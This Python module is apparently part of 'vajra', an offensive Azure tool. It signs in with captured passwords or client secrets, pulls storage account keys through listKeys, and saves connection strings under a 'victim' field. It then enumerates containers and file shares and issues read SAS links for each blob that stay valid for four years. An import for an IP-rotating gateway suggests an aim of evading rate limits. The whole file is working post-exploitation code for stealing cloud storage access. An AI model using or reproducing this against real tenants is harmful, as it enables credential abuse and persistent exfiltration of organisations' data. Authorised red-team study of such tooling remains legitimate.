import json, datetime, requests
from azure.identity import ClientSecretCredential, UsernamePasswordCredential
from datetime import datetime, timedelta
from azure.storage.blob import BlobServiceClient, generate_blob_sas, BlobSasPermissions
from vajra.models import azureStorageAccountExp, Admin
from vajra import db
from azure.storage.fileshare import generate_file_sas, ShareServiceClient, AccountSasPermissions
from azure.storage.blob import ContainerClient
from urllib.parse import urlparse
from requests_ip_rotator  import ApiGateway

# gateway = ApiGateway("https://management.azure.com/")
# gateway.start()
session = requests.Session()

def apiCall(uuid, url, method, contentType, data, accessToken):
    admin = Admin.query.filter_by(id=uuid).first()
    admin.azureUsage = admin.azureUsage + 1
    db.session.commit()
    headers = {"Authorization": "Bearer " + accessToken, "Content-Type": contentType}
    url = "https://management.azure.com/" + url

    

    if method == "GET":
        req = session.get(url, headers=headers, timeout=100)
        return req
    elif method == "POST":
        req = session.post(url, headers=headers, data=data)
        return req
    elif method == "PUT":
        req = session.put(url, headers=headers, data=data)
        return req
    elif method == "PATCH":
        req = session.patch(url, headers=headers, data=data)
        return req            
    elif method == "DELETE":
        req = session.delete(url, headers=headers)
        return req


def get_token_with_username_password(username, password, tenant_id, subscription_id):
    credential = UsernamePasswordCredential(
        tenant_id=tenant_id,
        client_id="1b730954-1685-4b74-9bfd-dac224a7b894",
        username=username,
        password=password
    )
    access_token = credential.get_token("https://management.azure.com/.default")
    return access_token.token

def get_token_with_client_id_secret(client_id, client_secret, tenant_id, subscription_id):
    credential = ClientSecretCredential(
        tenant_id=tenant_id,
        client_id=client_id,
        client_secret=client_secret
    )
    access_token = credential.get_token("https://management.azure.com/.default")
    return access_token.token



def list_blobs_and_files(uuid, subscription_id, access_token, username,  resourceName, resourceGroupName):
    # url = f"subscriptions/{subscription_id}/providers/Microsoft.Storage/storageAccounts?api-version=2023-01-01"
    # headers = {"Authorization": f"Bearer {access_token}"}
    # #response = requests.get(url, headers=headers)
    # response = apiCall(uuid, url, 'GET', None, "", access_token)

    account_name = resourceName
    resource_group = resourceGroupName
    keys_url = f"subscriptions/{subscription_id}/resourceGroups/{resource_group}/providers/Microsoft.Storage/storageAccounts/{account_name}/listKeys?api-version=2023-01-01"

    response = apiCall(uuid, keys_url, 'POST', None, "", access_token)
    check_account = azureStorageAccountExp.query.filter_by(uuid=uuid, account_name=account_name, victim=username).first()
    if check_account:
        db.session.query(azureStorageAccountExp).filter_by(uuid=uuid, account_name=account_name, victim=username).delete()
        db.session.commit()
        db.session.close()
    
    if response.status_code == 200:
        
        keys = response.json()["keys"]
        primary_key = keys[0]["value"]
        secondary_key = keys[1]["value"]
        connection_string_1 = f"DefaultEndpointsProtocol=https;AccountName={account_name};AccountKey={primary_key};EndpointSuffix=core.windows.net"
        connection_string_2 = f"DefaultEndpointsProtocol=https;AccountName={account_name};AccountKey={secondary_key};EndpointSuffix=core.windows.net"

        insertConnectionStrings = azureStorageAccountExp(uuid=uuid, account_name=account_name, connection_string_1=connection_string_1, 
                                                            connection_string_2=connection_string_2, key_1=primary_key, key_2 =secondary_key, victim=username)
        
        db.session.add(insertConnectionStrings);db.session.commit()
    else:
        insertConnectionStrings = azureStorageAccountExp(uuid=uuid, account_name=account_name, error=str(response.json()))
        db.session.add(insertConnectionStrings);db.session.commit()





    containers_url = f"subscriptions/{subscription_id}/resourceGroups/{resource_group}/providers/Microsoft.Storage/storageAccounts/{account_name}/blobServices/default/containers?api-version=2021-08-01"
    headers = {"Authorization": f"Bearer {access_token}"}
    #response = requests.get(containers_url, headers=headers)
    response = apiCall(uuid, containers_url, 'GET', None, "", access_token)
    containerfromDB = azureStorageAccountExp.query.filter_by(uuid=uuid, victim=username, account_name=account_name).first()
    if response.status_code == 200:
        containers = response.json()["value"]
        container_names = [container["name"] for container in containers]
        
        if containerfromDB:
            containerfromDB.containers = json.dumps(container_names)
        else:
            db.session.add(azureStorageAccountExp(uuid=uuid, account_name=account_name, victim=username, containers=json.dumps(container_names)))
            db.session.commit()
    else:
        db.session.add(azureStorageAccountExp(uuid=uuid, account_name=account_name, victim=username, containers=json.dumps("[]")))
        db.session.commit()
        #print(account_name, str(response.json()))

    db.session.commit()

    # Get list of file shares in Files account
    file_shares_url = f"/subscriptions/{subscription_id}/resourceGroups/{resource_group}/providers/Microsoft.Storage/storageAccounts/{account_name}/fileServices/default/shares?api-version=2019-06-01"
    #response = requests.get(file_shares_url, headers=headers)
    response = apiCall(uuid, file_shares_url, 'GET', None, "", access_token)
    fileshares = azureStorageAccountExp.query.filter_by(uuid=uuid, victim=username, account_name=account_name).first()
    if response.status_code == 200:
        file_shares = response.json()["value"]
        file_share_names = [file_share["name"] for file_share in file_shares]
        if fileshares:
            fileshares.fileshares = json.dumps(file_share_names)
        else:
            db.session.add(azureStorageAccountExp(uuid=uuid, account_name=account_name, victim=username, fileshares=json.dumps(file_share_names)))
    else:
        #fileshares.error = str(response.json())
        pass

    db.session.commit()




def files_from_folder_containers(container_name, connection_string, folder_path, account_key):

    expiry_time_days = 365 * 4
    blob_service_client = BlobServiceClient.from_connection_string(connection_string)
    container_client = blob_service_client.get_container_client(container_name)

    blobs = container_client.list_blobs(name_starts_with=folder_path)

    current_directory = {"folder":[], "files":[]}
    
    for blob in blobs:
        path = blob.name
        result_string = path[len(folder_path):]

        if "/" in result_string:
            
            folder_name = result_string.split("/")[0]
            if folder_name not in current_directory["folder"]:
                current_directory["folder"].append(folder_name)
        else:
            blob_client = container_client.get_blob_client(blob.name)
            sas_token = generate_blob_sas(
                account_name=blob_service_client.account_name,
                container_name=container_name,
                account_key=account_key,
                blob_name=blob.name,
                permission=BlobSasPermissions(read=True),
                start=datetime.utcnow(),
                expiry=datetime.utcnow() + timedelta(days=expiry_time_days)
            )
            current_directory["files"].append({"name":path, "size":blob.size, "sas_token": f"{blob_service_client.primary_endpoint}{container_name}/{blob.name}?{sas_token}"})

    return current_directory


def convert_to_mb_gb(kb):
    if kb < 1000:
        return (f"{kb:.2f} KB")
    elif  kb >= 1000000:
        gb = kb / 1024 / 1024 / 1024
        
        return (f"{gb:.2f} GB")
    else:
        mb = kb / 1024
        return (f"{mb:.2f} MB")

def get_files_and_folders_fileshares(connection_string, file_share_name, directory_path):
    
    share_service_client = ShareServiceClient.from_connection_string(connection_string)

    directory_client = share_service_client.get_share_client(file_share_name).get_directory_client(directory_path)

    # List files and subdirectories in directory
    files = list(directory_client.list_directories_and_files())
    current_directory = {"folder":[], "files":[]}
    for item in files:

        if item.is_directory:
            current_directory["folder"].append(item.name)
        else:
            file_client = directory_client.get_file_client(item.name)
            sas_token = generate_file_sas(
                account_name=share_service_client.account_name,
                share_name=file_share_name,
                file_path=file_client.file_path,
                account_key=share_service_client.credential.account_key,
                permission=AccountSasPermissions(read=True),
                expiry=datetime.utcnow() + timedelta(hours=1)
            )
            
            current_directory["files"].append({"name":item.name, "size":convert_to_mb_gb(item.size), "sas_token": f"{file_client.url}?{sas_token}"})
        #print(f"{file_client.url}?{sas_token}")
    return current_directory




def get_files_and_folders_container_sas_token(sas_token, directory_path):
    container_client = ContainerClient.from_container_url(sas_token)
    current_directory = {"folder":[], "files":[]}
    # List blobs in container
    try:
        blobs = list(container_client.list_blobs(name_starts_with=directory_path))
    except Exception as e:
        current_directory["error"] = str(e)
        return current_directory

    current_directory = {"folder":[], "files":[]}
    for item in blobs:

        if "/" in item.name[len(directory_path):]:
            folder_name = item.name[len(directory_path):].split("/")[0]
            if folder_name not in current_directory["folder"]:
                current_directory["folder"].append(folder_name)
        else:
            blob_client = container_client.get_blob_client(item.name)

            current_directory["files"].append({"name":item.name, "size":(item.size), "sas_token": f"{blob_client.url}"})

    return current_directory
    

def identity_data_type(url):
    parsed_url = urlparse(url)
    domain = parsed_url.netloc
    if "blob.core.windows.net" in domain:
        return "blob"
    elif "file.core.windows.net" in domain:
        return "file"
    else:
        False

def list_fileshares(connection_string):
    share_service_client = ShareServiceClient.from_connection_string(connection_string)
    fileshares = []
    for share in share_service_client.list_shares():
        fileshares.append(share.name)
    return fileshares

def list_containers(connection_string):
    blob_service_client = BlobServiceClient.from_connection_string(connection_string)
    containers = []
    for container in blob_service_client.list_containers():
        containers.append(container.name)
    return containers

def list_containers_sasToken(sas_token):
    containers = []
    blob_service_client = BlobServiceClient(account_url=sas_token)
    for container in blob_service_client.list_containers():
        containers.append(container.name)
    return containers

